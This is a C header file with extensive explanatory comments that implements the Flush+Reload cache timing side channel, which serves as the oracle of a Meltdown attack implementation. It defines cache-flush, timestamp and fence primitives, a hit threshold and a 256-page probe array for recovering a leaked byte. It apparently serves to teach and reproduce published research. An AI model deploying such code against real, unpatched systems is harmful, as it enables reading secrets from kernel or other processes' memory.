/*
 * flush_reload.h — Flush+Reload Cache Side Channel
 *
 * CK: before anything else, let's understand what makes this whole attack
 * possible at the measurement level. the CPU cache is fast, DRAM is slow,
 * and we can tell the difference with nanosecond (actually cycle-accurate)
 * precision using the rdtsc instruction.
 *
 * flush+reload works like this:
 *   1. clflush an address — evict it from ALL cache levels simultaneously
 *   2. let whatever we are watching potentially access that address
 *   3. time how long it takes us to reload that address
 *
 * if someone (or some transient instruction) loaded it while we weren't
 * looking, it'll be in L3 cache and our reload will be fast (~5-50 cycles).
 * if nobody touched it, we go all the way to DRAM and it's slow (~200+ cycles).
 *
 * that timing gap is our signal. that's the entire oracle. everything else
 * in the Meltdown attack is just figuring out how to get the CPU to load
 * a secret value into the cache using those transient out-of-order instructions.
 *
 * paper reference: Section 2.3 (Cache Attacks), Section 3 (Toy Example),
 *                  Section 4.2 (Building a Covert Channel)
 */

#ifndef FLUSH_RELOAD_H
#define FLUSH_RELOAD_H

#include <stdint.h>
#include <stddef.h>

/*
 * CK: the cache hit threshold — accesses below this cycle count are cache hits.
 *
 * 150 cycles is a reasonable default on most Intel x86-64 machines.
 * the L1 cache is typically 4-10 cycles, L2 is ~12 cycles, L3 is ~30-50 cycles.
 * DRAM is typically 200-300 cycles. so 150 is well between L3 and DRAM.
 *
 * if you're getting too many false positives (noise reporting hits when there
 * aren't any): lower this value.
 * if you're getting misses when there should be hits: raise this value.
 * the selftest in meltdown.c will help you calibrate.
 */
#define CACHE_HIT_THRESHOLD   150

/*
 * CK: probe array sizing.
 * 256 entries × 4096 bytes per entry = 1 MB total.
 *
 * why 256 entries? because we are leaking one byte at a time.
 * one byte has 256 possible values (0x00 to 0xFF). each value gets its
 * own page in the probe array. when the transient instruction accesses
 * probe_array[secret * 4096], it loads exactly one page — the one that
 * corresponds to the secret byte value. we just need to find which page
 * is now in cache.
 *
 * why 4096 bytes between entries (one full page)? because the hardware
 * prefetcher will NOT cross page boundaries (Intel Optimization Manual,
 * referenced in paper section 5.1). if we spaced entries closer together,
 * accessing one entry might bring adjacent entries into cache, giving us
 * false positives. one page gap = clean separation between signals.
 *
 * paper reference: Section 3 (Toy Example), Section 5.1 (Step 2)
 */
#define PROBE_ENTRIES         256
#define PROBE_PAGE_SIZE       4096
#define PROBE_SIZE            (PROBE_ENTRIES * PROBE_PAGE_SIZE)

/*
 * flush a single cache line containing addr from all cache levels
 *
 * CK: clflush is a privileged-ish instruction but it's actually usable
 * from user space on x86. it evicts the cache line containing the given
 * address from L1, L2, and L3 caches. next access will go all the way
 * to DRAM. this is what gives us the clean "before" state for each measurement.
 */
static inline void cache_flush(volatile void *addr)
{
    asm volatile("clflush 0(%0)\n" : : "r"(addr) : "memory");
}

/*
 * read the CPU timestamp counter (cycle counter)
 *
 * CK: rdtsc returns the number of CPU cycles since reset (roughly). it gives
 * us cycle-accurate timing which is what we need to distinguish cache hits
 * from DRAM accesses. the difference between a ~50 cycle L3 hit and a ~250
 * cycle DRAM access is very reliable once you have the right threshold.
 *
 * we're using the non-serializing version here (rdtsc, not rdtscp) for speed.
 * rdtscp would serialize and give more deterministic results but the extra
 * instruction in the timing loop adds noise. for our purposes the basic
 * rdtsc is accurate enough.
 */
static inline uint64_t read_tsc(void)
{
    uint32_t lo, hi;
    asm volatile("rdtsc" : "=a"(lo), "=d"(hi) :: "memory");
    return ((uint64_t)hi << 32) | lo;
}

/*
 * full memory fence
 *
 * CK: mfence serializes all memory operations — loads and stores. we use
 * this around our timed access to prevent the CPU from reordering the
 * rdtsc reads with the actual memory access we are trying to time. without
 * this, the CPU might start the memory access before rdtsc, or retire rdtsc
 * after the access, both of which corrupt our timing measurement.
 */
static inline void mem_fence(void)
{
    asm volatile("mfence" ::: "memory");
}

/* time a single memory access, return elapsed cycles */
uint64_t time_access(volatile uint8_t *addr);

/* flush all 256 pages of the probe array from cache */
void flush_probe_array(volatile uint8_t *probe_array);

/*
 * scan the probe array after transient execution to find which page was cached
 *
 * returns: 0-255 (the index of the cached page = the secret byte value)
 *          -1 if no cache hit was detected
 *
 * CK: we scan in a randomized order to avoid a subtle timing artifact.
 * if we always scan 0, 1, 2, ..., 255 in order, the time to reach entry N
 * includes the time already spent measuring entries 0 through N-1. that
 * accumulated time can make later entries appear slower than they are,
 * biasing results toward lower indices. random order eliminates this.
 *
 * paper reference: Section 5.1 (Step 3: Receiving the Secret)
 */
int scan_probe_array(volatile uint8_t *probe_array);

#endif /* FLUSH_RELOAD_H */
